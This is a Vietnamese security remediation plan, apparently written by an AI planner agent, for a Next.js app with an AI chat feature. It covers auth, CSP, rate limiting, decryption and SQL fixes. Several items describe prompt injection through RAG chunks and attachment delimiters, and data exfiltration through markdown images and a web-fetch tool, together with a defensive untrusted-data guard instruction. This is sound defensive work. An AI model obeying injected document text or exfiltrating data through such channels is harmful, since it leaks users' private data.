# Kế Hoạch Khắc Phục Audit Bảo Mật Mảng 1 & Mảng 2 (D1-F01..D1-F07, D2-F01..D2-F10)

- **Ngày tạo**: 2026-12-30
- **Tier**: Tier 2 — High-Risk (Auth, `src/proxy.ts`, `next.config.ts`, `*.server.ts`, `src/app/api/chat-stream/**`, `supabase/migrations/*.sql`)
- **Status**: Completed
- **Revision**: 2
- **Author**: Subagent @planner ([PLANNER_MODEL: Gemini 4 Neon (High)])
- **Nguồn Audit**: `docs/audits/2026-12-30/01-web-appsec-framework.md` (`D1-F01..D1-F07`) và `docs/audits/2026-12-30/02-ai-llm-rag-agentic.md` (`D2-F01..D2-F10`)

---

## Technical Plan

### 1. Mục Tiêu (Goal) & Out of Scope (What We're NOT Doing)

#### Mục tiêu (Goal)

Khắc phục triệt để toàn bộ **17 phát hiện bảo mật** từ báo cáo kiểm toán ngày 2026-12-30 thuộc **Mảng 1 (Web AppSec & Framework: `D1-F01..D1-F07`)** và **Mảng 2 (AI/LLM, RAG & Agentic Security: `D2-F01..D2-F10`)**:

1. **Mảng 1 (`D1-F01..D1-F07`)**:
   - **D1-F01 (P1)**: Thống nhất xác thực DB fail-closed (`requireApprovedUser()`) cho `requireUser()` và các API route tài nguyên (`conversations`, `conversations/[id]/branch`, `files`, `files/[id]/url`, `messages/[id]/*`, `gallery`, `gallery/[id]`, `image-studio/svg/[messageId]`, `projects`), đồng thời chặn SWR fetch/retry thừa trên màn hình chờ duyệt (`not_whitelisted`).
   - **D1-F02 (P1)**: Triển khai CSP nghiêm ngặt theo nonce (`src/proxy.ts` + `src/lib/config/csp.ts` + `src/app/layout.tsx` + `src/app/features/layout/providers.tsx`) loại bỏ `'unsafe-inline'` khỏi `script-src`, thu hẹp `img-src` khỏi wildcard `https:`, và tách CSP giữa `src/proxy.ts` (trang HTML) với `next.config.ts` (`/api/:path*`) để không phát sinh header `Content-Security-Policy` trùng lặp.
   - **D1-F03 (P2)**: Gắn `consumeRateLimit()` theo `userId` cho toàn bộ endpoint ghi, tải tệp, ký URL và truy vấn nặng chưa có giới hạn tần suất (`files/upload`, `conversations`, `conversations/[id]/branch`, `projects`, `gallery`, `gallery/[id]` DELETE, `files`, `files/[id]/url`, `messages/[id]/*`, `local-llm/health`, `admin/stats`, `admin/audit-log`).
   - **D1-F04 (P2)**: Tạo helper `readBoundedJsonBody(req, maxBytes)` đọc luồng byte thực tế (`ReadableStream` + hủy stream ngay khi vượt ngưỡng, chặn bypass `Transfer-Encoding: chunked`) trả `413 PAYLOAD_TOO_LARGE` / `400 VALIDATION_ERROR`; gắn vào `chatStreamCore.ts`, `POST /api/projects` và `PATCH /api/messages/[id]/tag`.
   - **D1-F05 (P2)**: Khóa chặt `decryptEncryptedText()` chỉ chấp nhận AES-256-GCM (từ chối CBC & plaintext) và chuyển toàn bộ 4 module mới (`byokVault.server.ts`, `codexEncryption.server.ts`, `promptStudioPersistence.server.ts`, `trashPersistence.server.ts`) sang `decryptEncryptedText()`.
   - **D1-F06 (P2)**: Bật `poweredByHeader: false` trong `next.config.ts` và thay `trustHost: true` cứng trong `src/lib/features/auth/auth.ts` bằng `resolveTrustHost()` có kiểm soát theo môi trường.
   - **D1-F07 (P3)**: Xóa `.or()` nội suy chuỗi tại `src/lib/features/gems/gems.ts` (thay bằng 2 truy vấn `.eq()` song song theo chuẩn `personas.ts`), và chuyển tải xuất Google Docs trong `googleDocsResolver.server.ts` sang kết nối HTTPS ghim IP DNS (`fetchPinnedHttpsGet()` trong `ssrfGuard.server.ts`).
2. **Mảng 2 (`D2-F01..D2-F10`)**:
   - **D2-F01 (P1)**: Cách ly Prompt Injection trong RAG (`ragContext.server.ts` + `chatStreamCore.ts`): escape delimiter và thẻ XML trong `filename`/`content`, thêm chỉ thị phòng thủ `RAG_UNTRUSTED_DATA_GUARD`, và chuyển khối trích đoạn KB ra khỏi `systemInstruction` sang `user` context part.
   - **D2-F02 (P1)**: Khóa tool `web_fetch_20250910` của Direct Anthropic trong `anthropic-stream.ts` theo đúng điều kiện `enableWebSearch && WEB_SEARCH_AVAILABLE`.
   - **D2-F03 (P1) & D2-F09 (P3)**: Thêm `isAllowedMarkdownImageUrl()` trong `xssProtection.ts`, tạo `SafeMarkdownImage` chặn auto-fetch ảnh từ host ngoài trong `BubbleMarkdown.tsx` và `WorkshopMessageMarkdown.tsx` (chuyển sang liên kết bấm mở an toàn có bản dịch VI/EN), đồng thời bọc `href={sanitizeUrl(href)}` cho thẻ `<a>`.
   - **D2-F04 (P2)**: Escape XML (gồm cả `"`) cho `truncatedQuery`, `chunk.filename`, và `preview` trong `ragReranker.server.ts`.
   - **D2-F05 (P2)**: Escape marker `<<<ATTACHMENT_DATA_START>>>` / `<<<ATTACHMENT_DATA_END>>>` trong nội dung trích xuất và lọc `<<<|>>>`/ký tự điều khiển trong tên tệp tại `attachmentProcessor.ts`.
   - **D2-F06 (P2)**: Tạo migration SQL `supabase/migrations/20261230133000_rag_rpc_user_ownership.sql` bổ sung tham số bắt buộc `p_user_id TEXT` và join `public.projects` kiểm soát sở hữu ở tầng SQL cho `match_project_knowledge` & `get_project_storage_bytes`, tự động apply `--remote` và chạy `npm run db:types`.
   - **D2-F07 (P3)**: Vô hiệu hóa thẻ đóng literal `</task_instructions>` và `</style_preferences>` trong `systemPromptBudget.ts`, `novelcrafter/promptBuilder.ts`, và `personas/prompt-builder.ts`.
   - **D2-F08 (P3)**: Thêm trần `MAX_TOOL_CALLS_PER_ROUND = 8` trong `chatToolTypes.ts` và áp dụng an toàn giao thức (trả lỗi `TOOL_CALL_LIMIT_EXCEEDED` cho các lệnh vượt ngưỡng thay vì làm lệch cặp `tool_use`/`tool_result`) trên cả 4 vòng lặp stream (`gemini`, `anthropic`, `openuncensored`, `venice`).
   - **D2-F10 (P3)**: Chèn ghi chú nền tảng ngắn gọn `RAG_EMPTY_HIT_NOTICE` vào ngữ cảnh hệ thống khi tìm kiếm KB dự án trả 0 đoạn trích (`ragEnabled && !contextChunks`) để model không bịa trích dẫn từ tài liệu dự án.

#### Out of Scope (What We're NOT Doing)

- **KHÔNG** loại bỏ nhánh AES-256-CBC hoặc plaintext fallback khỏi `decryptText()` cho dữ liệu cũ (`messages.ts`, `conversations`, `gallery`, `legacyStoryStorage.server.ts`). Việc migrate dữ liệu tin nhắn cũ sang 100% GCM thuộc một chiến dịch database backfill riêng.
- **KHÔNG** chuyển `GET /api/user/allowed-models` (`src/app/api/user/allowed-models/route.ts:12`) hay `GET /api/batch-gen-quota` (`src/app/api/batch-gen-quota/route.ts:21`) sang `requireApprovedUser()`, vì màn hình chờ duyệt (`AccessPendingScreen` + `useAllowedModels`) cần đọc trạng thái `rank: "not_whitelisted"` và hạn mức hiện tại.
- **KHÔNG** gỡ `'unsafe-inline'` khỏi `style-src` (Framer Motion, Radix UI và `highlight.js` cần inline style attributes; `D1-F02` chỉ yêu cầu gỡ `'unsafe-inline'` khỏi `script-src` và thu hẹp `img-src`).
- **KHÔNG** tắt `code_execution_20250522` của Anthropic (container sandbox độc lập, không phải vector exfiltration như `web_fetch_20250910`, đã được khóa hành vi tại `src/app/api/chat-stream/streaming/anthropic-stream.test.ts:232`).
- **KHÔNG** chỉnh sửa các báo cáo kiểm toán tĩnh trong `docs/audits/2026-12-30/*.md` (giữ nguyên làm bằng chứng snapshot tại thời điểm kiểm toán).
- **KHÔNG** xử lý các mảng kiểm toán 3–10 (RLS/DB mở rộng ngoài `D2-F06`, CWV, WCAG, FinOps, Supply Chain, Observability, Compliance).

---

### 2. Tài Liệu Cần Tham Chiếu (Pre-Work Reading) & Skills Loaded & Applied

#### Tài liệu quản trị & quy chuẩn đã đọc (`read_file`)

- `.agents/rules/00-core.md`, `.agents/rules/01-workflow.md`, `.agents/rules/02-bilingual-writing.md`
- `src/app/api/AGENTS.md`, `src/lib/AGENTS.md`, `src/components/AGENTS.md`, `supabase/AGENTS.md`
- `docs/audits/2026-12-30/01-web-appsec-framework.md` (`D1-F01..D1-F07`)
- `docs/audits/2026-12-30/02-ai-llm-rag-agentic.md` (`D2-F01..D2-F10`)
- `node_modules/next/dist/docs/app/guides/content-security-policy.md` và `node_modules/next/dist/docs/app/api-reference/file-conventions/proxy.md` (tài liệu chính thức Next.js `16.5.3` đi kèm gói cài đặt)
- `docs/database-schema.md:490-585`, `docs/security.md:1-50`
- `scripts/verify-plan.mjs`, `scripts/verify-security-guards.mjs` (`SG-01..SG-09`), `.agents/scripts/plan-scope.js`, `tests/architecture/fitness.test.ts` (`AF-01..AF-07`)

#### Skills Loaded & Applied

- **`.agents/skills/api-patterns/SKILL.md`**: Áp dụng chuẩn `AppError` (`ValidationError`, `UnauthorizedError`, `AccessPendingError`, `UserBlockedError`, `RateLimitError`, `AppError(..., 413, "PAYLOAD_TOO_LARGE")`) và response helpers (`success`, `errorFromAppError`, `rateLimitError`, `error`) cho toàn bộ API routes trong `D1-F01`, `D1-F03`, `D1-F04`.
- **`.agents/skills/database-migration/SKILL.md`**: Áp dụng quy tắc idempotency, `BEGIN; ... COMMIT;`, `SET search_path`, `REVOKE/GRANT`, quy trình auto-apply `--remote` (kèm nhánh fallback `DbPushMissingLocalError`), kiểm chứng `pg_proc` read-only, và cập nhật `docs/database-schema.md`, `docs/security.md`, `docs/CHANGELOG.md` cho `D2-F06`.
- **`.agents/skills/streaming-patterns/SKILL.md`**: Bảo toàn 100% wire format SSE (`token`, `meta`, `ragSources`, `thinking`, `functionCall`, `done`, `error`) và cleanup abort/timeout trên `chatStreamCore.ts`, `gemini-stream.ts`, `anthropic-stream.ts`, `openuncensored-stream.ts`, `venice-stream.ts` cho `D2-F01`, `D2-F02`, `D2-F08`, `D2-F10`.
- **`.agents/skills/add-translation/SKILL.md`**: Đồng bộ 1:1 khóa mới (`markdownExternalImageBlocked`, `markdownOpenExternalImage`) trên cả `vi.ts` và `en.ts`, dùng duy nhất `useLanguage()` + `t("key")`, tuân thủ STE-lite và Fixed Bilingual UI Glossary.
- **`.agents/skills/vikini-investigate/SKILL.md`**: Thực hiện đầy đủ `/blast-radius` (static import, dynamic import, DI/interface, transitive callers, mocked tests) cho toàn bộ module chia sẻ bị chỉnh sửa ở Mục 3.

---

### 3. Assumptions, Blast-Radius & Cross-Task Dependencies

#### Verified Facts & Assumptions (`[SRC]` / `[CMD]` / `[URL]`)

1. **Auth & UX pending-approval (`D1-F01`)**:
   - `[SRC]` `src/app/api/conversations/auth.ts:25-39` hiện chỉ kiểm tra `session?.user?.email` từ JWT.
   - `[SRC]` `src/lib/features/auth/requireApprovedUser.ts:30-39` đọc DB trực tiếp qua `getUserProfileStrict(userId)` và ném `UnauthorizedError (401)`, `ServiceUnavailableError (503)`, `UserBlockedError (403)`, `AccessPendingError (403)`.
   - `[SRC]` `src/app/features/chat/components/ChatApp.tsx:62,89` gọi `useConversation()` vô điều kiện kể cả khi `!isAuthed` hoặc `isPendingAccess === true`, và `src/app/features/chat/hooks/useConversation.ts:75-79` gọi `useSWR("/api/conversations", fetcher)` không lọc retry trên `401/403`. Truyền `useConversation(isAuthed && !isPendingAccess)` từ `ChatApp.tsx` và tắt retry SWR với HTTP `401/403` triệt tiêu hoàn toàn bão request 403 trên màn hình chờ duyệt.
   - `[SRC]` `tests/e2e/helpers/mock-session.ts:3-8` dùng `rank: "pro"` (`isAuthed = true`, `isPendingAccess = false`), nên `tests/e2e/auth-flow.spec.ts`, `user-journey.spec.ts`, `a11y.spec.ts` không bị ảnh hưởng.
   - `[SRC]` `src/app/api/user/allowed-models/route.ts:12` và `src/app/api/batch-gen-quota/route.ts:21` đọc DB trực tiếp và phục vụ trạng thái user `not_whitelisted` — giữ nguyên hành vi.
2. **Next.js `16.5.3` Strict CSP & `next-themes` (`D1-F02`)**:
   - `[SRC]` `node_modules/next/dist/docs/app/guides/content-security-policy.md:189-203` xác nhận: để loại bỏ `'unsafe-inline'` bằng nonce trong Next.js 16 App Router, cần `src/proxy.ts` sinh nonce mỗi request và đặt cả `x-nonce` lẫn `Content-Security-Policy` lên request headers, đồng thời trang phải render động (`await headers()` trong `src/app/layout.tsx` tự động bật dynamic rendering cho toàn bộ cây route).
   - `[SRC]` `node_modules/next/dist/docs/app/guides/content-security-policy.md:455-525` & `[URL]` Next.js 16 Turbopack + `experimental.sri` báo cáo lỗi chưa gắn hash ổn định cho inline RSC Flight/bootstrap chunks (`self.__next_f.push`), nên **nonce qua `src/proxy.ts` + `'strict-dynamic'`** là giải pháp chính thức và an toàn nhất.
   - `[SRC]` `node_modules/next/dist/docs/app/api-reference/file-conventions/proxy.md:72-80,272-282` & `[URL]` xác nhận hai điều kiện bắt buộc: (a) nếu định nghĩa `Content-Security-Policy` ở CẢ `next.config.ts` (`/:path*`) VÀ `src/proxy.ts`, trình duyệt sẽ nhận 2 header CSP giao cắt làm chặn script có nonce — do đó chuyển hoàn toàn CSP trang HTML sang `src/proxy.ts`, còn `next.config.ts` chỉ đặt CSP tĩnh `default-src 'none'; frame-ancestors 'none'` riêng cho `/api/:path*`; (b) `src/proxy.ts` **PHẢI** khai báo tường minh `export const config = { matcher: ["/((?!api(?:/|$)|_next/static|_next/image|favicon\\.ico).*)"] }` và **KHÔNG** bỏ qua header `next-router-prefetch` / `purpose: prefetch`, vì bỏ qua prefetch sau khi gỡ CSP ở `next.config.ts` sẽ tạo lỗ hổng zero-CSP HTML khi client gửi `GET /` kèm header `Purpose: prefetch`.
   - `[SRC]` `src/lib/features/voice/audioPcmCapture.ts:147` nạp `/worklets/pcm16-processor.js` qua `audioWorklet.addModule()`. Do `'strict-dynamic'` làm trình duyệt bỏ qua `'self'` trong `script-src`, `buildPageCspHeader()` bổ sung `worker-src 'self'` và `WP-02` kiểm chứng thực tế `audioWorklet.addModule('/worklets/pcm16-processor.js')` trên production build (nếu trình duyệt chặn worklet do `'strict-dynamic'`, fallback hợp lệ là `script-src 'self' 'nonce-${nonce}'` không `'strict-dynamic'` vì Vikini không tải script bên thứ 3 và toàn bộ chunk nằm ở `'self'`, tuyệt đối không khôi phục `'unsafe-inline'`).
   - `[SRC]` `src/app/layout.tsx:41,52` chứa duy nhất 1 inline script ứng dụng (`LANGUAGE_BOOTSTRAP_SCRIPT`); truyền `nonce={nonce}` trước `dangerouslySetInnerHTML={{ __html: LANGUAGE_BOOTSTRAP_SCRIPT }}` vẫn vượt qua `SG-01` (`scripts/verify-security-guards.mjs:389-394`).
   - `[SRC]` `node_modules/next-themes/dist/index.d.ts:44` và `node_modules/next-themes/dist/index.mjs:1` xác nhận `ThemeProvider` hỗ trợ gốc prop `nonce?: string` (gắn `nonce={typeof window === "undefined" ? d : ""}` + `suppressHydrationWarning` cho cả `<script>` khởi tạo theme và `<style>` tắt transition).
   - `[CMD]` `git grep` xác nhận `placehold.co`, `images.unsplash.com`, `picsum.photos` (`next.config.ts:17-31`) có `0` tham chiếu trong `src/` và `tests/`. Ảnh nội bộ nằm ở `/features/*.png` (`'self'`), Supabase Storage (`https://otqhztwogsvsfeuwhrom.supabase.co`), `data:`/`blob:`, và Google OAuth avatar (`https://*.googleusercontent.com`).
3. **Bounded JSON & Chat Stream (`D1-F04`)**:
   - `[SRC]` `src/app/api/chat-stream/route.ts:41-47` hiện kiểm tra `content-length` trước auth và trả `400 PAYLOAD_TOO_LARGE` (`src/app/api/chat-stream/route.test.ts:124,323`); `handleChatStreamCore({ req, userId })` nhận `{ req, userId }` (`src/app/api/chat-stream/route.test.ts:238`). Đặt stream byte-cap `readBoundedJsonBody(req, getMaxChatStreamPayloadSize())` tại `src/app/api/chat-stream/chatStreamCore.ts:109` vừa chặn `Transfer-Encoding: chunked` với `413 PAYLOAD_TOO_LARGE` + hoàn trả quota tự động (`src/app/api/chat-stream/route.ts:101`), vừa giữ nguyên 100% contract `src/app/api/chat-stream/route.test.ts`.
   - `[SRC]` `src/app/api/projects/route.ts:63` và `src/app/api/messages/[id]/tag/route.ts:21` gọi `await req.json()` không bọc lỗi JSON — thay bằng `readBoundedJsonBody` trả `400 VALIDATION_ERROR` khi JSON hỏng và `413 PAYLOAD_TOO_LARGE` khi vượt trần.
4. **Strict GCM Decryption (`D1-F05`)**:
   - `[SRC]` `src/lib/core/brandedTypes.ts:30-36,75-77` cho thấy `parseEncryptedText()` chấp nhận cả `GCM_CIPHERTEXT_RE` và `LEGACY_CBC_CIPHERTEXT_RE`, nên `decryptEncryptedText()` (`src/lib/core/encryption.ts:83-89`) hiện chưa chặn CBC nếu gọi trực tiếp. Bổ sung kiểm tra `if (!isGcmEncryptedText(validated))` trong `decryptEncryptedText()` bảo đảm chỉ giải mã GCM.
   - `[SRC]` `src/lib/features/novelcrafter/storyEncryption.server.ts:130-131` ủy quyền trực tiếp cho `decryptCodexJsonField` trong `codexEncryption.server.ts`, nên chuyển `codexEncryption.server.ts` sang `decryptEncryptedText()` tự động bao phủ cả `storyEncryption.server.ts`.
5. **NextAuth `trustHost` (`D1-F06`)**:
   - `[SRC]` `playwright.config.ts:44` đã cấu hình sẵn `AUTH_TRUST_HOST: "true"`.
   - `[URL]` Auth.js v5 tự tin cậy `process.env.VERCEL` trên hạ tầng Vercel nơi Edge ghi đè `X-Forwarded-Host`, nhưng yêu cầu tắt `trustHost` trên production self-hosted trừ khi bật tường minh `AUTH_TRUST_HOST=true` sau reverse proxy có ghi đè host.
6. **Architecture Fitness (`AF-01..AF-07`)**:
   - `[SRC]` `src/lib/AGENTS.md:5-11` và `tests/architecture/fitness.test.ts:1-120`:
     - `AF-01` cấm `src/components/ui/**` import `@/app/` — do đó đặt `SafeMarkdownImage.tsx` tại `src/app/components/SafeMarkdownImage.tsx` (cùng thư mục với `AccessPendingScreen.tsx`) để cả `BubbleMarkdown.tsx` và `WorkshopMessageMarkdown.tsx` dùng chung và gọi được `useLanguage()`.
     - `AF-06` cấm thêm cross-feature import giữa `src/lib/features/*` — do đó đặt `promptSanitization.ts` tại `src/lib/utils/promptSanitization.ts` để `core/`, `projects/`, `novelcrafter/`, `personas/`, `chat-stream/` cùng import sạch không tạo cạnh chéo.
7. **SQL Migration & `SG-07` (`D2-F06`)**:
   - `[SRC]` `scripts/verify-security-guards.mjs:524-621` theo dõi hàm `SECURITY DEFINER` theo khóa `${fnName}/${arity}`. Migration mới phải `DROP FUNCTION IF EXISTS` 2 chữ ký cũ (`match_project_knowledge/4`, `get_project_storage_bytes/1`) và gắn `SET search_path` ngay trên `CREATE OR REPLACE FUNCTION` của 2 chữ ký mới (`match_project_knowledge/5`, `get_project_storage_bytes/2`) để `SG-07` PASS 100%.
   - `[CMD]` `git grep "get_project_storage_bytes" src/ tests/` xác nhận không có caller TS trực tiếp trong `src/` ngoài `src/types/database.types.ts:861` và `scripts/verify-rls-negative-probe.ts:135`.

#### Phân Tích Blast-Radius (`/blast-radius`)

| Shared Symbol / Module                                                                                    | Caller (`file:line`)                                                                                                                                                                                                                                                                                                                                                                                              | Tầng | Cách tham chiếu            | Usage Pattern                                                                                                         | Compatible? (`Yes`/`No` + Kế hoạch đồng bộ)                                                                                                                                                                                                          |
| :-------------------------------------------------------------------------------------------------------- | :---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :--: | :------------------------- | :-------------------------------------------------------------------------------------------------------------------- | :--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `requireUser` (`src/app/api/conversations/auth.ts:25`)                                                    | `src/app/api/conversations/route.ts:63,128,183,256,300`; `src/app/api/conversations/[id]/branch/route.ts:24`; `src/app/api/files/route.ts:30,64`; `src/app/api/files/[id]/url/route.ts:23`; `src/app/api/messages/[id]/route.ts:14`; `src/app/api/messages/[id]/favorite/route.ts:17`; `src/app/api/messages/[id]/tag/route.ts:17`                                                                                |  1   | `static import`            | Kiểm tra `if (!auth.ok) return auth.response; const { userId } = auth;` (không đọc `auth.session`)                    | **Yes** — giữ nguyên `RequireUserResponse`, trả thêm 403/503 fail-closed. Mocked tests tại `conversations/route.test.ts`, `conversations/[id]/branch/route.test.ts`, `messages/[id]/route.test.ts` cần chuyển mock sang `requireApprovedUser`.       |
| `useConversation` (`src/app/features/chat/hooks/useConversation.ts:69`)                                   | `src/app/features/chat/components/ChatApp.tsx:89`; `src/app/features/layout/hooks/useAppFrameState.ts:28`; `src/app/features/image-gen/components/hooks/useImageGenStudio.ts:46`; `src/app/features/novelcrafter/hooks/useNovelcrafterStory.ts:60`; `src/app/projects/[id]/page.tsx:35`; `src/components/features/projects/ProjectSettingsModal.tsx:50`; `src/app/features/chat/hooks/useConversation.test.ts:39` | 1–2  | `static import`            | `useConversation()` không tham số                                                                                     | **Yes** — thêm tham số tùy chọn `enabled = true` (tương thích ngược 100%); chỉ `src/app/features/chat/components/ChatApp.tsx:89` truyền `isAuthed && !isPendingAccess`.                                                                              |
| `decryptEncryptedText` (`src/lib/core/encryption.ts:83`)                                                  | `src/lib/core/encryption.test.ts:119-129`; (mới) `src/lib/features/byok/byokVault.server.ts:91`, `src/lib/features/novelcrafter/codexEncryption.server.ts:61`, `src/lib/features/novelcrafter/promptStudioPersistence.server.ts:62`, `src/lib/features/novelcrafter/trashPersistence.server.ts:42`                                                                                                                | 1–2  | `static import`            | Giải mã GCM 3 phần; `src/lib/features/novelcrafter/storyEncryption.server.ts:131` gọi qua `codexEncryption.server.ts` | **No (test mocks)** — `src/lib/features/novelcrafter/promptStudioPersistence.server.test.ts:18` và `src/lib/features/novelcrafter/trashPersistence.server.test.ts:25` đang mock `decryptText` -> bắt buộc cập nhật mock sang `decryptEncryptedText`. |
| `getGemsForUser` (`src/lib/features/gems/gems.ts:241`)                                                    | `src/app/api/gems/route.ts` (GET), `src/lib/features/gems/gems.test.ts:413-431`                                                                                                                                                                                                                                                                                                                                   |  1   | `static import`            | Đọc premade + user gems                                                                                               | **No (`src/lib/features/gems/gems.test.ts:428`)** — test cũ assert `expect(mockOr).toHaveBeenCalledTimes(2)`. Cập nhật `Loại C` sang 2 truy vấn `.eq()` song song.                                                                                   |
| `validateSafeUrl` / `resolveSafeUrl` (`src/lib/core/ssrfGuard.server.ts:99,181`)                          | `src/lib/features/chat/googleDocsResolver.server.ts:244`; `src/lib/core/ssrfGuard.server.test.ts`; `src/lib/features/chat/googleDocsResolver.server.test.ts:18`                                                                                                                                                                                                                                                   |  1   | `static import` + `mock`   | Gọi `resolveSafeUrl` + helper mới `fetchPinnedHttpsGet`                                                               | **No (`src/lib/features/chat/googleDocsResolver.server.test.ts:18`)** — test đang mock `validateSafeUrl` + `globalThis.fetch`. Cập nhật `Loại C` mock `resolveSafeUrl` + `fetchPinnedHttpsGet`.                                                      |
| `buildRAGContext` / `injectRAGIntoSystemPrompt` (`src/lib/features/projects/ragContext.server.ts:61,179`) | `src/app/api/chat-stream/chatStreamCore.ts:69-70,719,800`; `src/lib/features/projects/ragContext.server.test.ts:35-36,315-350`; `src/app/api/chat-stream/chatStreamCore.test.ts:120-122`                                                                                                                                                                                                                          |  1   | `static import` + `mock`   | Thay `injectRAGIntoSystemPrompt` bằng `applyRAGContext(sysPrompt, contents, ragContext)`                              | **No (`chatStreamCore.ts`, 2 test files)** — cập nhật đồng bộ `chatStreamCore.ts` và cập nhật `Loại C` cho `ragContext.server.test.ts` + `chatStreamCore.test.ts`.                                                                                   |
| `match_project_knowledge` / `get_project_storage_bytes` (SQL RPCs)                                        | `src/lib/features/projects/knowledge.server.ts:327`; `src/lib/features/projects/knowledge.server.test.ts:647,667`; `scripts/verify-rls-negative-probe.ts:128,135`; `src/types/database.types.ts:861,877`                                                                                                                                                                                                          | 1–2  | RPC call + generated types | Thêm tham số bắt buộc `p_user_id`                                                                                     | **No (breaking RPC signature)** — cập nhật migration + caller `knowledge.server.ts` + `verify-rls-negative-probe.ts` + `npm run db:types` + `Loại C` trong `knowledge.server.test.ts`.                                                               |
| `MAX_TOOL_CALLS_PER_ROUND` (`src/app/api/chat-stream/tools/chatToolTypes.ts`)                             | `src/app/api/chat-stream/streaming/gemini-stream.ts:521`; `src/app/api/chat-stream/streaming/anthropic-stream.ts:505`; `src/app/api/chat-stream/streaming/openuncensored-stream.ts:488`; `src/app/api/chat-stream/streaming/venice-stream.ts:427`                                                                                                                                                                 |  1   | `static import`            | Giới hạn số tool call thực thi mỗi vòng, trả error result cho lệnh dư                                                 | **Yes** — không đổi chữ ký `ChatStreamParams`, bảo toàn 100% các test dưới 8 tool call/vòng.                                                                                                                                                         |
| `next.config.ts` `headers()` + `poweredByHeader`                                                          | `src/lib/config/securityHeaders.test.ts:3-51`                                                                                                                                                                                                                                                                                                                                                                     |  1   | `static import`            | Test kiểm tra CSP trong `rootRule` (`/:path*`)                                                                        | **No (`src/lib/config/securityHeaders.test.ts:33-38`)** — chuyển CSP trang sang `src/proxy.ts` + `src/lib/config/csp.ts`; cập nhật `Loại C` trong `securityHeaders.test.ts` và thêm `csp.test.ts` + `proxy.test.ts`.                                 |

#### Cross-Task Dependencies

- **Thứ tự bắt buộc**:
  1. Tạo các module nền thuần không phụ thuộc trước (`src/lib/utils/requestBody.ts`, `src/lib/utils/promptSanitization.ts`, `src/lib/config/csp.ts`).
  2. Triển khai `D1-F05` (`encryption.ts` -> 4 module `.server.ts`) và `D1-F07` (`ssrfGuard.server.ts` -> `googleDocsResolver.server.ts`).
  3. Triển khai `D1-F01` (`auth.ts` -> `useConversation.ts`/`ChatApp.tsx` -> routes) đồng thời `D1-F03` (rate limits) & `D1-F04` (`readBoundedJsonBody`) để cập nhật mock các route test 1 lần gọn gàng.
  4. Triển khai `D2-F06` migration SQL -> apply `--remote` -> `npm run db:types` -> cập nhật `knowledge.server.ts` & `verify-rls-negative-probe.ts`.
  5. Triển khai `D2-F01` + `D2-F10` (`ragContext.server.ts` -> `chatStreamCore.ts`), `D2-F02`/`D2-F08` (stream loops), `D2-F03`/`D2-F09` (`xssProtection.ts` -> `vi.ts`/`en.ts` -> `SafeMarkdownImage.tsx` -> `BubbleMarkdown.tsx` & `WorkshopMessageMarkdown.tsx`), `D2-F04`, `D2-F05`, `D2-F07`.
  6. Triển khai `D1-F02` + `D1-F06` (`next.config.ts`, `src/proxy.ts`, `layout.tsx`, `providers.tsx`, `auth.ts`) và chạy full production build + CSP Playwright runtime probe sau cùng.

---

### 4. Bảng Verified Versions (2026)

| Thành phần                                   | Phiên bản cài đặt (`package.json`)                           | Trạng thái & Nguồn đối chiếu (2026)                                                                                                                                                       |
| :------------------------------------------- | :----------------------------------------------------------- | :---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `next`                                       | `^16.5.3` (`package.json:70`)                                | Verified (`node_modules/next/dist/docs/app/guides/content-security-policy.md`, `proxy.md`): dùng `src/proxy.ts` thay `middleware.ts`, hỗ trợ nonce + `'strict-dynamic'` trên dynamic SSR. |
| `react` / `react-dom`                        | `^19.2.3` (`package.json:73-74`)                             | Verified (`docs/audits/2026-12-30/01-web-appsec-framework.md:14`): vượt mốc vá CVE-2025-55182/66478; hỗ trợ thuộc tính `nonce` khi hydration.                                             |
| `next-auth`                                  | `^5.0.0-beta.32` (`package.json:71`)                         | Verified (`[URL]` Auth.js v5): vượt CVE-2026-73421/73419; hỗ trợ `trustHost` theo env `AUTH_TRUST_HOST`/`VERCEL`.                                                                         |
| `next-themes`                                | `^0.4.6` (`package.json:72`)                                 | Verified (`node_modules/next-themes/dist/index.d.ts:44`, `node_modules/next-themes/dist/index.mjs:1`): hỗ trợ gốc `ThemeProvider` prop `nonce?: string` cho inline script & style.        |
| `@anthropic-ai/sdk`                          | `^0.71.2` (`package.json:45`)                                | Verified (`[URL]` Anthropic Beta API): hỗ trợ `web_fetch_20250910` và `web_search_20250305` độc lập; cần khóa `web_fetch_20250910` theo quyền `enableWebSearch`.                          |
| `@supabase/supabase-js`                      | `^2.89.0` (`package.json:58`)                                | Verified: hỗ trợ typed `rpc()` với chữ ký mới từ `npm run db:types`.                                                                                                                      |
| `supabase` CLI                               | `^3.8.0` (`package.json:115`)                                | Verified (`supabase/AGENTS.md:11-18`): mặc định local, bắt buộc truyền `--remote`, `--yes`, `--read-only`.                                                                                |
| `react-markdown` / `rehype-sanitize`         | `^10.1.0` / `^6.0.0` (`package.json:75,79`)                  | Verified (`src/app/features/chat/components/BubbleMarkdown.tsx:167-189`): cho phép override component `img` và `a` sau bước `rehypeSanitize`.                                             |
| `zod`                                        | `^4.6.7` (`package.json:82`)                                 | Verified (`src/lib/core/brandedTypes.ts:6`): hỗ trợ `.brand<T>()` và `safeParse`.                                                                                                         |
| `vitest` / `@playwright/test` / `fast-check` | `^4.1.12` / `^1.62.1` / `^5.0.1` (`package.json:93,107,117`) | Verified: chạy co-located unit/property tests và E2E/CSP visual verification.                                                                                                             |
| `node`                                       | `24.x` (`package.json:120`)                                  | Verified: hỗ trợ `node:crypto.randomBytes`, `net.BlockList`, `https.request({ lookup, servername })`, `ReadableStream`.                                                                   |

---

### 5. Files Cần Chỉnh Sửa / Tạo Mới

#### Tệp tạo mới (`[NEW]`)

- [NEW] `src/lib/config/csp.ts` — Sinh nonce mật mã (`crypto.randomBytes(16).toString("base64")`), dựng `buildPageCspHeader()` (`script-src 'self' 'nonce-...' 'strict-dynamic'`, thu hẹp `img-src`) và `API_CSP_HEADER` (`D1-F02`).
- [NEW] `src/lib/config/csp.test.ts` — Co-located unit & negative tests cho `csp.ts`.
- [NEW] `src/proxy.ts` — Next.js 16 Proxy gắn `x-nonce` & `Content-Security-Policy` cho trang HTML (`D1-F02`).
- [NEW] `src/proxy.test.ts` — Co-located tests xác minh nonce duy nhất mỗi request và matcher loại trừ `/api`/`_next/static`.
